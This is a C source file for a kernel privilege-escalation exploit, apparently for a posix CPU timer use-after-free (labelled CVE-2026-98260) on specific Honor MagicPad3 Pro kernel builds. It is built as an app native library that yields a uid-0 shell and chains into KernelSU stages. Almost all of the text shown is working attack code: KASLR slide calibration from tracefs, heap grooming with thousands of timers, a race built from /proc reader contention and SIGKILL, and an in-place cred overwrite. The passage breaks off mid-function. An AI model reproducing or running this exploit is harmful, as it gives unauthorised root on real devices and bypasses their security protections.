/*
 * CVE-2026-98260 - posix cpu timers: unprivileged uid-0 shell
 * Target : Honor MagicPad3 Pro 13.3 YLP-W00 / MagicOS 10.0.0,
 *          11.0.0.109 or 11.0.0.117(SP4)
 * Kernel : 6.12.38-android16-5-gfde7767f6ef6-abogki481467632-4k (verified)
 *          6.12.58-android16-6-g3a7ac1674240-abogki541502914-4k (verified)
 *          6.12.58-android16-6-g142ddad31e60-abogki576095858-4k (static, 117)
 * SELinux: Enforcing
 * Patches: absent
 * Mitig. : KASLR=on SMEP=on SMAP=on PAN=on; KASAN compiled but disabled
 * Status : EXP(root shell) - shell executes as uid 0 under SELinux
 *
 * This copy is built as the app's native library (libmagicroot.so) and is
 * entered through the deployed launcher, which dlopens it and calls
 * cve98260_main() or cve98260_wait().  The exploit itself is unchanged:
 * the child re-execs /proc/self/exe (the launcher) for the private exec cred
 * and the wait child.  CVE_ROOT_SCRIPT, when set, is executed by that uid-0
 * child after the cred write; it is the hand-off point for the KernelSU
 * stages.
 *
 * Instead of pointing the task at a fake cred (exp.c), this stage modifies a
 * real cred in place.  A child execs this binary; the exec allocates a private
 * cred (cred_jar, bytes_req 0xb8, call-site low21 from the profile:
 * 0x19c474 on 11.0.0.109, 0x1935e4 on 11.0.0.117) which is leaked
 * from the kmem trace.  The child blocks on a pipe while the stale timer node
 * is reaped against a payload whose single rb_erase writes
 *
 *     [cred + 8] = 0          (uid/gid of the exec'd child)
 *
 * With cred->uid now 0, the child calls setuid(0): the kernel accepts it
 * without CAP_SETUID because kuid == old->uid, and sets euid/fsuid to 0.
 * cred == real_cred stays true, the SELinux blob stays valid, and execve of
 * /system/bin/sh copies the cred through the normal commit_creds path.
 *
 * The resulting task is uid 0 inside u:r:shell:s0 with the exec capability
 * fixup (bounding set only), so it owns root files by DAC but has no
 * CAP_DAC_OVERRIDE; it is not unrestricted system root.
 *
 * Default action prints id and the context; pass "shell" for an interactive
 * shell.  On any unverified state the process parks without reaping.  A
 * keeper parent (lifecycle.h), a separate session, ignored SIGPIPE, and
 * KSU_CHAIN_HELD/PARKED markers keep that state visible without letting a
 * closed runner pipe or process-group signal kill the launcher.
 */
#define _GNU_SOURCE
#include <stdio.h>
#include <stdarg.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <errno.h>
#include <fcntl.h>
#include <poll.h>
#include <sched.h>
#include <signal.h>
#include <stdint.h>
#include <stdatomic.h>
#include <time.h>
#include <pthread.h>
#include <sys/mman.h>
#include <sys/socket.h>
#include <sys/stat.h>
#include <sys/syscall.h>
#include <sys/wait.h>
#include <sys/ptrace.h>
#include <sys/prctl.h>
#include <sys/ioctl.h>

#include "vuln_precheck.h"
#include "trace_ids.h"
#include "lifecycle.h"
#include "ksu_child.h"

#define TR "/sys/kernel/tracing"
#define CPU_TRIG 2
#define NTIMERS 4096
#define VICTIM_IDX 2048
#define PREFILL_TIMERS 4096
#define HELPER_STACK (1 << 20)
#define READER_THREADS 32
#define READER_OK_MIN 8
#define PAGE 4096UL
#define SPRAY_MAX 32768
#define MAX_SOCKS 1024

#define STATIC_TIMER_SITE (cve98260_active_profile->timer_site)
#define TIMER_SITE_LOW21  (cve98260_active_profile->timer_low21)
#define TIMER_ALLOC       (cve98260_active_profile->timer_alloc)

#define CRED_SITE_LOW21 (cve98260_active_profile->cred_low21)
#define CRED_REQ        (cve98260_active_profile->cred_req)
#define CRED_ALLOC      (cve98260_active_profile->cred_alloc)
#define CRED_UID_OFF    (cve98260_active_profile->cred_uid_off)
#define CRED_EUID_OFF   (CRED_UID_OFF + 0x10)

/* KernelSU adaptation (app stage). */
#define PLANT_ZERO    0   /* [target] = 0 */
#define PLANT_PTR     1   /* [target] = stale node address A */
#define PLANT_SELINUX 2   /* [selinux_state + slide - 7] = 0 */

#define SELINUX_STATE_STATIC (cve98260_active_profile->selinux_state)
#define CRED_CAP_EFFECTIVE   (CRED_UID_OFF == 4 ? 0x38ULL : 0x40ULL)

#define KSU_MAGIC1 0xdeadbeefU
#define KSU_MAGIC2 0xcafebabeU
#define KSU_IOCTL_GRANT_ROOT 0x4b01UL

extern const unsigned char bridge_kernelsu_start[], bridge_kernelsu_end[];
extern const unsigned char bridge_kernelsu_next_start[], bridge_kernelsu_next_end[];
extern const unsigned char bridge_resukisu_start[], bridge_resukisu_end[];
extern const unsigned char bridge_kowsu_start[], bridge_kowsu_end[];
extern const unsigned char bridge_sukisu_start[], bridge_sukisu_end[];
extern const unsigned char tclean_start[], tclean_end[];

struct ev {
    unsigned type;
    int pid;
    unsigned long long site, ptr, req, alloc;
    unsigned long long pfn;
    unsigned order;
    unsigned long long gfp;
    unsigned migratetype;
    unsigned long long tstamp;
};

struct page_alloc_ev {
    unsigned long long pfn, gfp, tstamp;
    unsigned order, migratetype;
    int cpu;
    int pid;
};

static _Atomic int g_go, g_stop, g_reader_slot;
static _Atomic int g_exec_tid, g_target_tgid, g_abort;
static int g_reader_fds[READER_THREADS];
static unsigned g_reader_iters[READER_THREADS];
static int g_ready_w = -1, g_ack_r = -1, g_tid_w = -1, g_pick_r = -1;
/* PLANT_PTR defers arming until the parent picks a bit16=1 victim; other
 * plants keep the original fixed-index arm-at-create path. */
static int g_defer_arm;
static int g_cpu = CPU_TRIG;
static unsigned long long g_base;
static int g_held;
static unsigned long long g_held_since;
static pid_t g_last_victim;
static int g_status_sent;
static int g_root_ok;
static timer_t g_timers[NTIMERS];
static unsigned long long g_slide;
/* Patched module image shared with the exec thread (created before fork). */
static int g_ko_memfd = -1;
static unsigned long long g_ko_memfd_size;
static int g_tc_memfd = -1;
static unsigned long long g_tc_memfd_size;
/* Unpatched manager module, also captured before the plant, for a load probe. */
static int g_stock_memfd = -1;
static unsigned long long g_stock_memfd_size;
static unsigned long long g_timer_site;
static unsigned long long g_cred_site;
static struct page_alloc_ev g_palloc[65536];
static int g_palloc_n;

static void logf(const char *fmt, ...)
{
    va_list ap, ap2;

    va_start(ap, fmt);
    vprintf(fmt, ap);
    if (cve_lifecycle_log_fd >= 0) {
        va_copy(ap2, ap);
        vdprintf(cve_lifecycle_log_fd, fmt, ap2);
        va_end(ap2);
    }
    va_end(ap);
    (void)fsync(STDOUT_FILENO);
    if (cve_lifecycle_log_fd >= 0)
        (void)fsync(cve_lifecycle_log_fd);
}

static void log_worker_stat(void)
{
    char b[512];
    ssize_t n;
    int fd;
    char *nl;

    fd = open("/proc/self/stat", O_RDONLY);
    if (fd < 0)
        return;
    n = read(fd, b, sizeof(b) - 1);
    close(fd);
    if (n <= 0)
        return;
    b[n] = 0;
    nl = strchr(b, '\n');
    if (nl)
        *nl = 0;
    logf("WORKER_PID=%d\n", (int)getpid());
    if (getenv("CVE_STAT_FULL")) {
        logf("WORKER_STAT_FULL=%s\n", b);
    } else {
        int pid = 0, ppid = 0;
        char comm[64] = {0};
        char state = '?';

        if (sscanf(b, "%d (%63[^)]) %c %d", &pid, comm, &state, &ppid) == 4)
            logf("WORKER_STAT=%d (%s) %c %d\n", pid, comm, state, ppid);
        else
            logf("WORKER_STAT=%s\n", b);
    }
}

static int wr(const char *p, const char *s)
{
    int fd = open(p, O_WRONLY);
    if (fd < 0) return -1;
    int r = write(fd, s, strlen(s));
    close(fd);
    return r < 0 ? -1 : 0;
}
static void pin(int cpu)
{
    cpu_set_t set; CPU_ZERO(&set); CPU_SET(cpu, &set);
    sched_setaffinity(0, sizeof(set), &set);
}
static unsigned u32(const unsigned char *b, size_t o){unsigned v;memcpy(&v,b+o,4);return v;}
static unsigned long long u64(const unsigned char *b, size_t o){unsigned long long v;memcpy(&v,b+o,8);return v;}

static void enable_events(void)
{
    static const char *evs[] = {
        "enable_event:kmem:kmem_cache_alloc\n",
        "enable_event:kmem:mm_page_free\n",
        "enable_event:kmem:mm_page_alloc\n",
    };
    for (unsigned i = 0; i < sizeof(evs)/sizeof(evs[0]); i++)
        wr(TR "/events/kmem/rss_stat/trigger", evs[i]);
    /* Experimental: only when an exec event id was supplied/probed. */
    if (EV_SCHED_PROCESS_EXEC)
        wr(TR "/events/kmem/rss_stat/trigger",
           "enable_event:sched:sched_process_exec\n");
    if (wr(TR "/buffer_size_kb", "16384\n") != 0)
        logf("[trace] buffer_size_kb write failed\n");
}

static void drain_cpu(int cpu)
{
    unsigned char tmp[65536];
    char path[128];
    snprintf(path, sizeof(path), TR "/per_cpu/cpu%d/trace_pipe_raw", cpu);
    int fd = open(path, O_RDONLY | O_NONBLOCK);
    if (fd < 0) return;
    while (read(fd, tmp, sizeof(tmp)) > 0)
        ;
    close(fd);
}
static void trace_truncate(void)
{
    int fd = open(TR "/trace", O_WRONLY | O_TRUNC);

    if (fd >= 0)
        close(fd);
}

static void trace_start(void)
{
    wr(TR "/tracing_on", "0");
    trace_truncate();
    for (int c = 0; c < 8; c++)
        drain_cpu(c);
    wr(TR "/tracing_on", "1");
}
static void trace_stop(void) { wr(TR "/tracing_on", "0"); }

/*
 * Drop the page events buffered while the timers were built; a plain
 * write to trace does not clear it, an O_TRUNC open resets every online
 * CPU.
 */
static void trace_clear(void)
{
    wr(TR "/tracing_on", "0");
    trace_truncate();
    wr(TR "/tracing_on", "1");
}

static unsigned long long now_ns(void)
{
    struct timespec ts;

    clock_gettime(CLOCK_MONOTONIC, &ts);
    return (unsigned long long)ts.tv_sec * 1000000000ULL + ts.tv_nsec;
}

static long read_cpu(int cpu, unsigned char *buf, size_t cap)
{
    char path[128]; size_t tot = 0;
    snprintf(path, sizeof(path), TR "/per_cpu/cpu%d/trace_pipe_raw", cpu);
    int fd = open(path, O_RDONLY | O_NONBLOCK);
    if (fd < 0) return -1;
    while (tot < cap) {
        ssize_t r = read(fd, buf + tot, cap - tot);
        if (r <= 0) break;
        tot += (size_t)r;
    }
    close(fd);
    return (long)tot;
}

/*
 * Trace record field offsets come from tracefs format files at runtime.
 * On android13-5.15 mm_page_alloc stores gfp_flags as a 4-byte gfp_t at
 * offset 20 and migratetype at offset 24, whereas 6.12 stores gfp_flags as
 * an 8-byte unsigned long at offset 24 and migratetype at offset 32.
 * Hardcoding the 6.12 offsets read migratetype (0) as gfp on 5.15, which
 * made is_spray_data_page() reject every spray allocation.
 */
struct trace_field_pos {
    int off, size;
};

static struct trace_field_pos fp_ka_site, fp_ka_ptr, fp_ka_req, fp_ka_alloc;
static struct trace_field_pos fp_pf_pfn, fp_pf_order;
static struct trace_field_pos fp_pa_pfn, fp_pa_order, fp_pa_gfp, fp_pa_mig;
static int g_fields_ready = 0;

/*
 * Offsets come from DZL2 boot.img BTF (trace_event_raw_mm_page_alloc size 32:
 * ent size 8 at 0, pfn at 8, order at 16, gfp_flags (gfp_t 4B) at 20, migratetype at 24).
 * tracefs format/id files are not readable by shell on this build (test2 showed
 * SELinux/permission denied via fopen on format), so do not open them at all.
 */
static int trace_fields_init(void)
{
    if (g_fields_ready)
        return 0;
    fp_ka_site = (struct trace_field_pos){8, 8};
    fp_ka_ptr = (struct trace_field_pos){16, 8};
    fp_ka_req = (struct trace_field_pos){24, 8};
    fp_ka_alloc = (struct trace_field_pos){32, 8};
    fp_pf_pfn = (struct trace_field_pos){8, 8};
    fp_pf_order = (struct trace_field_pos){16, 4};
    fp_pa_pfn = (struct trace_field_pos){8, 8};
    fp_pa_order = (struct trace_field_pos){16, 4};
    fp_pa_gfp = (struct trace_field_pos){20, 4};
    fp_pa_mig = (struct trace_field_pos){24, 4};
    g_fields_ready = 1;
    logf("[trace] BTF offsets set (no format file open): page_alloc pfn=%d order=%d gfp=%d/%d mig=%d\n",
         fp_pa_pfn.off, fp_pa_order.off, fp_pa_gfp.off, fp_pa_gfp.size, fp_pa_mig.off);
    return 0;
}

static size_t field_span_end(size_t p, struct trace_field_pos a)
{
    return p + (size_t)a.off + (size_t)a.size;
}

static unsigned long long field_u64(const unsigned char *b, size_t p,
                                    struct trace_field_pos fp)
{
    if (fp.size == 8)
        return u64(b, p + (size_t)fp.off);
    return (unsigned long long)u32(b, p + (size_t)fp.off);
}

static int parse_events(const unsigned char *b, size_t n, struct ev *out, int max)
{
    int cnt = 0;

    if (!g_fields_ready)
        return 0;
    for (size_t base = 0; base + PAGE <= n; base += PAGE) {
        unsigned long long commit = u64(b, base + 8);
        unsigned long long ts = u64(b, base);
        size_t o = base + 16, end = base + 16 + commit;
        if (end > base + PAGE) end = base + PAGE;
        if (end < base + 16) end = base + 16;
        while (o + 4 <= end) {
            unsigned hdr = u32(b, o), tl = hdr & 31, td = hdr >> 5;
            size_t total; int data = 0;
            if (tl == 29) {
                unsigned long long delta;

                if (!td || o + 8 > end) break;
                total = 4 + u32(b, o + 4);
                delta = ((unsigned long long)u32(b, o + 4) << 27) | td;
                ts += delta;
            } else if (tl == 30) {
                if (o + 8 > end) break;
                total = 8;
                ts = ((unsigned long long)u32(b, o + 4) << 27) | td;
            } else if (tl == 31) {
                if (o + 8 > end) break;
                total = 8;
            } else if (tl == 0) {
                if (o + 8 > end) break;
                total = 4 + u32(b, o + 4);
                data = 1;
                ts += td;
            } else {
                total = 4 + tl * 4;
                data = 1;
                ts += td;
            }
            size_t ev_end = o + total;
            if (ev_end > end || ev_end < o) ev_end = end;
            size_t p = o + (tl == 0 ? 8 : 4);
            if (data && cnt < max && p + 8 <= ev_end) {
                unsigned type = u32(b, p) & 0xffff;

                if (EV_SCHED_PROCESS_EXEC &&
                    type == EV_SCHED_PROCESS_EXEC) {
                    struct ev *e = &out[cnt++];
                    memset(e, 0, sizeof(*e));
                    e->type = type;
                    e->tstamp = ts;
                    memcpy(&e->pid, b + p + 4, 4);
                } else if (type == EV_KMEM_CACHE_ALLOC || type == EV_KMALLOC) {
                    size_t need = field_span_end(p, fp_ka_site);
                    if (field_span_end(p, fp_ka_ptr) > need) need = field_span_end(p, fp_ka_ptr);
                    if (field_span_end(p, fp_ka_req) > need) need = field_span_end(p, fp_ka_req);
                    if (field_span_end(p, fp_ka_alloc) > need) need = field_span_end(p, fp_ka_alloc);
                    if (need <= ev_end) {
                        struct ev *e = &out[cnt++];
                        memset(e, 0, sizeof(*e));
                        e->type = type;
                        e->tstamp = ts;
                        memcpy(&e->pid, b + p + 4, 4);
                        e->site = field_u64(b, p, fp_ka_site);
                        e->ptr = field_u64(b, p, fp_ka_ptr);
                        e->req = field_u64(b, p, fp_ka_req);
                        e->alloc = field_u64(b, p, fp_ka_alloc);
                    }
                } else if (type == EV_MM_PAGE_FREE) {
                    size_t need = field_span_end(p, fp_pf_pfn);
                    if (field_span_end(p, fp_pf_order) > need) need = field_span_end(p, fp_pf_order);
                    if (need <= ev_end) {
                        struct ev *e = &out[cnt++];
                        memset(e, 0, sizeof(*e));
                        e->type = type;
                        e->tstamp = ts;
                        memcpy(&e->pid, b + p + 4, 4);
                        e->pfn = field_u64(b, p, fp_pf_pfn);
                        e->order = (unsigned)field_u64(b, p, fp_pf_order);
                    }
                } else if (type == EV_MM_PAGE_ALLOC) {
                    size_t need = field_span_end(p, fp_pa_pfn);
                    if (field_span_end(p, fp_pa_order) > need) need = field_span_end(p, fp_pa_order);
                    if (field_span_end(p, fp_pa_gfp) > need) need = field_span_end(p, fp_pa_gfp);
                    if (field_span_end(p, fp_pa_mig) > need) need = field_span_end(p, fp_pa_mig);
                    if (need <= ev_end) {
                        struct ev *e = &out[cnt++];
                        memset(e, 0, sizeof(*e));
                        e->type = type;
                        e->tstamp = ts;
                        memcpy(&e->pid, b + p + 4, 4);
                        e->pfn = field_u64(b, p, fp_pa_pfn);
                        e->order = (unsigned)field_u64(b, p, fp_pa_order);
                        e->gfp = field_u64(b, p, fp_pa_gfp);
                        e->migratetype = (unsigned)field_u64(b, p, fp_pa_mig);
                    }
                }
            }
            if (total < 4) break;
            o += total;
        }
    }
    return cnt;
}

static int ev_is_timer_alloc(const struct ev *e, int pid)
{
    if (e->type != EV_KMEM_CACHE_ALLOC)
        return 0;
    if (pid >= 0 && e->pid != pid)
        return 0;
    if (e->req != TIMER_ALLOC || e->alloc != TIMER_ALLOC)
        return 0;
    if (g_timer_site)
        return e->site == g_timer_site;
    return (e->site & 0x1fffff) == TIMER_SITE_LOW21;
}

/*
 * Non-destructive live verification of the mm_page_alloc field offsets using
 * only trace_pipe_raw (which shell can read). Faulting 256 anonymous pages on
 * our pinned CPU generates known order-0 allocations whose gfp_flags carry
 * __GFP_MOVABLE (0x08) and migratetype < 16. If fp_pa_gfp/fp_pa_mig were wrong
 * these checks fail and we refuse before any UAF setup or evict_start.
 */
static int verify_page_alloc_fields(unsigned char *raw, struct ev *evs)
{
    const size_t pages = 256;
    unsigned char *p;
    int n_own = 0, n_order0 = 0, n_mov = 0, n_mig_ok = 0;
    unsigned long long sg0 = 0, sg1 = 0;
    unsigned sm0 = 0, sm1 = 0;
    int ns = 0;

    p = (unsigned char *)mmap(NULL, pages * PAGE, PROT_READ | PROT_WRITE,
                              MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (p == MAP_FAILED) {
        logf("[-] page_alloc self-check mmap failed errno=%d\n", errno);
        return -1;
    }
    trace_clear();
    trace_start();
    for (size_t i = 0; i < pages; i++)
        p[i * PAGE] = (unsigned char)(i & 0xff);
    usleep(3000);
    trace_stop();

    long n = read_cpu(g_cpu, raw, 32u << 20);
    int me = (int)getpid();
    int c = n > 0 ? parse_events(raw, (size_t)n, evs, 300000) : 0;
    munmap(p, pages * PAGE);

    for (int i = 0; i < c; i++) {
        if (evs[i].type != EV_MM_PAGE_ALLOC || evs[i].pid != me)
            continue;
        n_own++;
        if (evs[i].order == 0) {
            n_order0++;
            if (evs[i].gfp & 0x8ULL)
                n_mov++;
        }
        if (evs[i].migratetype < 16)
            n_mig_ok++;
        if (ns == 0) {
            sg0 = evs[i].gfp;
            sm0 = evs[i].migratetype;
            ns = 1;
        } else if (ns == 1) {
            sg1 = evs[i].gfp;
            sm1 = evs[i].migratetype;
            ns = 2;
        }
    }
    logf("[trace] page_alloc live self-check: own=%d order0=%d gfp_mov=%d mig_ok=%d s0=%#llx(m=%u) s1=%#llx(m=%u)\n",
         n_own, n_order0, n_mov, n_mig_ok, sg0, sm0, sg1, sm1);
    if (n_order0 < 16 || n_mov * 2 < n_order0 || n_mig_ok * 2 < n_own) {
        logf("[-] page_alloc field offsets failed live self-check; refusing before UAF\n");
        return -1;
    }
    return 0;
}

static unsigned long long calibrate_base(unsigned char *raw, struct ev *evs)
{
    unsigned long long hist[64] = {0}; int hcnt[64] = {0}; int hc = 0;
    unsigned long long recent[32] = {0}; int rn = 0;
    unsigned long long timer_site = 0;
    int me = getpid();
    int made = 0;
    trace_start();
    for (int i = 0; i < 512; i++) {
        struct sigevent ev; timer_t t;
        memset(&ev, 0, sizeof(ev)); ev.sigev_notify = SIGEV_NONE;
        if (timer_create(CLOCK_MONOTONIC, &ev, &t))
            break;
        made++;
    }
    usleep(3000);
    trace_stop();
    long n = read_cpu(g_cpu, raw, 32u << 20);
    int c = n > 0 ? parse_events(raw, (size_t)n, evs, 300000) : 0;
    /*
     * Learn the live timer allocation call-site from this batch of 512
     * timers.  Only records matching the profile's timer cache size and our
     * pid are considered; the dominant site wins.  The call-site moves with
     * the KASLR slide, so the static low21 from the profile is only a
     * fallback for the first boot layout.
     */
    {
        unsigned long long cand[64]; int cc[64], nc = 0, best = -1;

        for (int i = 0; i < c; i++) {
            int k, f = 0;

            if (evs[i].type != EV_KMEM_CACHE_ALLOC || evs[i].pid != me ||
                evs[i].req != TIMER_ALLOC || evs[i].alloc != TIMER_ALLOC)
                continue;
            for (k = 0; k < nc; k++)
                if (cand[k] == evs[i].site) { cc[k]++; f = 1; break; }
            if (!f && nc < 64) { cand[nc] = evs[i].site; cc[nc] = 1; nc++; }
        }
        for (int k = 0; k < nc; k++)
            if (best < 0 || cc[k] > cc[best]) best = k;
        if (best >= 0 && cc[best] >= 64) {
            g_timer_site = cand[best];
            logf("[base] live timer_site=%#llx records=%d\n",
                   g_timer_site, cc[best]);
        }
    }
    for (int i = 0; i < c; i++) {
        if (evs[i].type == EV_MM_PAGE_ALLOC && evs[i].order == 1) {
            if (rn < 32) recent[rn++] = evs[i].pfn;
            else {
                memmove(recent, recent + 1, 31 * sizeof(recent[0]));
                recent[31] = evs[i].pfn;
            }
        } else if (ev_is_timer_alloc(&evs[i], me) && rn) {
            unsigned long long slab = evs[i].ptr & ~0x1fffULL;

            if (!timer_site)
                timer_site = evs[i].site;
            for (int j = 0; j < rn; j++) {
                unsigned long long b = slab - (recent[j] << 12);
                int f = 0;
                for (int k = 0; k < hc; k++)
                    if (hist[k] == b) { hcnt[k]++; f = 1; break; }
                if (!f && hc < 64) { hist[hc] = b; hcnt[hc] = 1; hc++; }
            }
        }
    }
    unsigned long long best = 0; int bestc = 0;
    for (int k = 0; k < hc; k++)
        if (hcnt[k] > bestc) { bestc = hcnt[k]; best = hist[k]; }
    logf("[base] made=%d best=%#llx count=%d\n", made, best, bestc);
    if (timer_site) {
        g_slide = timer_site - STATIC_TIMER_SITE;
        logf("[base] timer_site=%#llx slide=%#llx\n", timer_site, g_slide);
        if ((g_slide & 0xFFFULL) != 0) {
            logf("[-] slide %#llx is not page-aligned; timer_site profile mismatch, refusing\n",
                   g_slide);
            return 0;
        }
    }
    return bestc >= 4 ? best : 0;
}

static void kick_rss(void)
{
    size_t n = (size_t)32 << 20;
    char *p = mmap(NULL, n, PROT_READ | PROT_WRITE,
                   MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);

    if (p == MAP_FAILED)
        return;
    for (size_t i = 0; i < n; i += PAGE)
        p[i] = 1;
    munmap(p, n);
}

static timer_t *g_prefill;
static int g_prefill_n;

static void prefill_timers(int n)
{
    struct sigevent ev;

    g_prefill = calloc((size_t)n, sizeof(*g_prefill));
    if (!g_prefill)
        return;
    memset(&ev, 0, sizeof(ev));
    ev.sigev_notify = SIGEV_NONE;
    for (int i = 0; i < n; i++) {
        if (timer_create(CLOCK_MONOTONIC, &ev, &g_prefill[i]))
            break;
    }
    g_prefill_n = n;
}

/*
 * DZL2 trigger for CVE-2026-98260.
 *
 * On 6.12, exec_mmap() acquires mmap_lock via mmap_read_lock_killable(), so a
 * SIGKILL arriving while locker threads hold mmap_lock aborts exec_mmap() with
 * -EINTR and begin_new_exec() skips posix_cpu_timers_exit() before exit_itimers().
 * On A176BXXS9DZL2 (5.15.197) disassembly of exec_mmap shows:
 *   - down_write_killable(&sig->exec_update_lock) at exec_mmap+0x50, then
 *   - uninterruptible down_read(&old_mm->mmap_lock) at exec_mmap+0x60 (state 2,
 *     TASK_UNINTERRUPTIBLE in rwsem_down_read_slowpath), and only a core_state
 *     check afterwards.
 * Therefore mmap_lock mprotect contention cannot turn exec_mmap into -EINTR on
 * DZL2: exec_mmap eventually succeeds, begin_new_exec runs posix_cpu_timers_exit
 * and exit_itimers, and the zombie has an empty timerqueue (test3 silent miss).
 *
 * Instead, contend exec_mmap's killable exec_update_lock (signal + 0x400) from
 * concurrent /proc readers: proc_pid_personality and proc_pid_syscall both take
 * down_read_killable(&task->signal->exec_update_lock) and hold it across
 * ptrace_may_access() and seq_printf(). Independent open fds per reader give
 * independent seq_file locks, so readers overlap on multiple CPUs and keep
 * exec_update_lock read-locked. rwsem_write_trylock only succeeds on count==0,
 * and rwsem_try_write_lock sets HANDOFF and fails while readers are active,
 * after which the slowpath checks signal_pending_state (TASK_KILLABLE 0x102)
 * for a pending SIGKILL (pending.signal byte 1 bit 0) and returns -EINTR.
 *
 * killer_fn spins on tgkill(tgid, old_etid, 0). That returns ESRCH only after
 * de_thread's exchange_tids and release_task(L)->detach_pid() have unlinked
 * the original etid struct pid from L. Sending SIGKILL right after ESRCH keeps
 * it pending while Y finishes release_task(L), unshare_files, set_mm_exe_file
 * and inode_permission (none of which checks signals before exec_mmap), so
 * exec_mmap fails with -EINTR and begin_new_exec skips both
 * posix_cpu_timers_exit() and exit_itimers(). point_of_no_return is already set
 * (begin_new_exec+0xd0), and bprm_execve skips force_fatal_sig(SIGSEGV) because
 * SIGKILL is already pending, so get_signal() exits Y via SIGKILL do_exit():
 * exit_itimers() frees k_itimer via RCU while the stale node stays linked in
 * Y->posix_cputimers until parent waitpid() reaps Y.
 */
static int reader_fn(void *x)
{
    unsigned slot = (unsigned)atomic_fetch_add(&g_reader_slot, 1);
    char buf[128];
    unsigned long long spin = 0;
    unsigned good = 0;

    (void)x;
    pin((int)(slot % 8U));
    if (slot >= READER_THREADS || g_reader_fds[slot] < 0)
        _exit(0);
    while (!atomic_load(&g_stop) && !atomic_load(&g_abort) &&
           spin < 4000000ULL) {
        ssize_t r = pread(g_reader_fds[slot], buf, sizeof(buf), 0);
        /* A positive byte count proves show() ran past down_read_killable
         * and ptrace_may_access and formatted seq_printf into the buffer. */
        if (r > 0)
            good++;
        if ((++spin & 15ULL) == 0)
            g_reader_iters[slot] = good;
    }
    g_reader_iters[slot] = good;
    _exit(0);
    return 0;
}

static int zombie_seen_proc(int tgid)
{
    char path[48], buf[256];
    int fd;
    ssize_t n;

    snprintf(path, sizeof(path), "/proc/%d/stat", tgid);
    fd = open(path, O_RDONLY);
    if (fd < 0)
        return 1; /* gone (ESRCH/ENOENT) */
    n = read(fd, buf, sizeof(buf) - 1);
    close(fd);
    if (n <= 0)
        return 0;
    buf[n] = 0;
    char *p = strrchr(buf, ')');
    return p && p[1] == ' ' && (p[2] == 'Z' || p[2] == 'X');
}

static int killer_fn(void *x)
{
    int tid = 0, tgid;
    unsigned long long spin = 0;

    (void)x;
    pin(2);
    while (!(tid = atomic_load(&g_exec_tid)) && !atomic_load(&g_abort) &&
           spin++ < 200000000ULL)
        sched_yield();
    if (!tid || atomic_load(&g_abort)) {
        atomic_store(&g_stop, 1);
        _exit(0);
    }
    tgid = atomic_load(&g_target_tgid);
    spin = 0;
    for (;;) {
        long r = syscall(SYS_tgkill, tgid, tid, 0);
        if (r < 0 && errno == ESRCH)
            break;
        if ((++spin & 0x3ffffULL) == 0 && atomic_load(&g_abort))
            break;
        sched_yield();
    }
    if (!atomic_load(&g_abort)) {
        /* First SIGKILL immediately, then keep re-sending for up to ~40 ms so
         * both the pre-sleep signal check and any TASK_KILLABLE schedule wake
         * in rwsem_down_write_slowpath see SIGKILL. Stop once Y is a zombie
         * (do_exit has already run exit_itimers by then). */
        for (int i = 0; i < 200; i++) {
            syscall(SYS_tgkill, tgid, tgid, SIGKILL);
            if (i >= 8 && (i & 3) == 0 && zombie_seen_proc(tgid))
                break;
            usleep(200);
        }
        syscall(SYS_tgkill, tgid, tgid, SIGKILL);
    }
    atomic_store(&g_stop, 1);
    _exit(0);
    return 0;
}

static int spawn_vm_helper(int (*fn)(void *))
{
    void *st = mmap(NULL, HELPER_STACK, PROT_READ | PROT_WRITE,
                    MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (st == MAP_FAILED) return -1;
    int p = clone(fn, (char *)st + HELPER_STACK, CLONE_VM | SIGCHLD, NULL);
    if (p < 0) munmap(st, HELPER_STACK);
    return p;
}

static void target_abort(int code)
{
    atomic_store(&g_abort, 1);
    _exit(code);
}

static void *exec_thread(void *x)
{
    struct sigevent ev_none, ev_victim;
    struct itimerspec dormant;
    char b = 'R', ack;
    char *const argv[] = {
        (char *)"uaf_plant", (char *)"--exec-ok", NULL
    };
    char *const envp[] = { NULL };
    int tid;
    (void)x;
    pin(2);
    prctl(PR_SET_NAME, "yexec", 0, 0, 0);
    tid = (int)syscall(SYS_gettid);
    atomic_store(&g_exec_tid, tid);
    memset(&ev_none, 0, sizeof(ev_none));
    ev_none.sigev_notify = SIGEV_NONE;
    memset(&ev_victim, 0, sizeof(ev_victim));
    ev_victim.sigev_notify = SIGEV_SIGNAL;
    ev_victim.sigev_signo = SIGRTMIN;
    memset(&dormant, 0, sizeof(dormant));
    dormant.it_value.tv_sec = 3600;

    if (write(g_ready_w, &b, 1) != 1) target_abort(117);
    if (read(g_ack_r, &ack, 1) != 1) target_abort(118);

    if (g_defer_arm) {
        /* PLANT_PTR: sigevent is fixed at timer_create(); create every
         * timer victim-shaped and arm only the one the parent selects. */
        for (int i = 0; i < NTIMERS; i++)
            if (timer_create(CLOCK_THREAD_CPUTIME_ID, &ev_victim, &g_timers[i]))
                target_abort(120);
    } else {
        /* SELINUX/ZERO: original fixed-index path, armed at creation. */
        for (int i = 0; i < NTIMERS; i++) {
            struct sigevent *e = (i == VICTIM_IDX) ? &ev_victim : &ev_none;

            if (timer_create(CLOCK_THREAD_CPUTIME_ID, e, &g_timers[i]))
                target_abort(120);
            if (i == VICTIM_IDX && timer_settime(g_timers[i], 0, &dormant, NULL))
                target_abort(121);
        }
    }
    if (write(g_tid_w, &tid, sizeof(tid)) != sizeof(tid)) target_abort(122);
    {
        int pick = 0;

        /*
         * The parent validates all timer allocations and, for PLANT_PTR,
         * selects a fully owned slab whose stale node address carries
         * CAP_SYS_MODULE. A bad or missing selection exits here, before
         * exec, so no stale timer or zombie is created.
         */
        alarm(30);
        if (read(g_pick_r, &pick, sizeof(pick)) != sizeof(pick)) {
            alarm(0);
            atomic_store(&g_abort, 1);
            target_abort(124);
        }
        alarm(0);
        if (pick <= 0 || pick > NTIMERS) {
            atomic_store(&g_abort, 1);
            target_abort(125);
        }
        /* Only the deferred path needs to arm here; the fixed-index path
         * already armed VICTIM_IDX during creation and pick is just a gate. */
        if (g_defer_arm &&
            timer_settime(g_timers[pick - 1], 0, &dormant, NULL)) {
            atomic_store(&g_abort, 1);
            target_abort(121);
        }
    }
    atomic_store(&g_go, 1);
    execve("/proc/self/exe", argv, envp);
    _exit(123);
}

static void run_target(void)
{
    pthread_t th;
    sigset_t set;
    char path[128], alt[128];
    int ok_fds = 0, nspawn = 0;
    unsigned long long good_sum = 0;

    atomic_store(&g_target_tgid, (int)getpid());
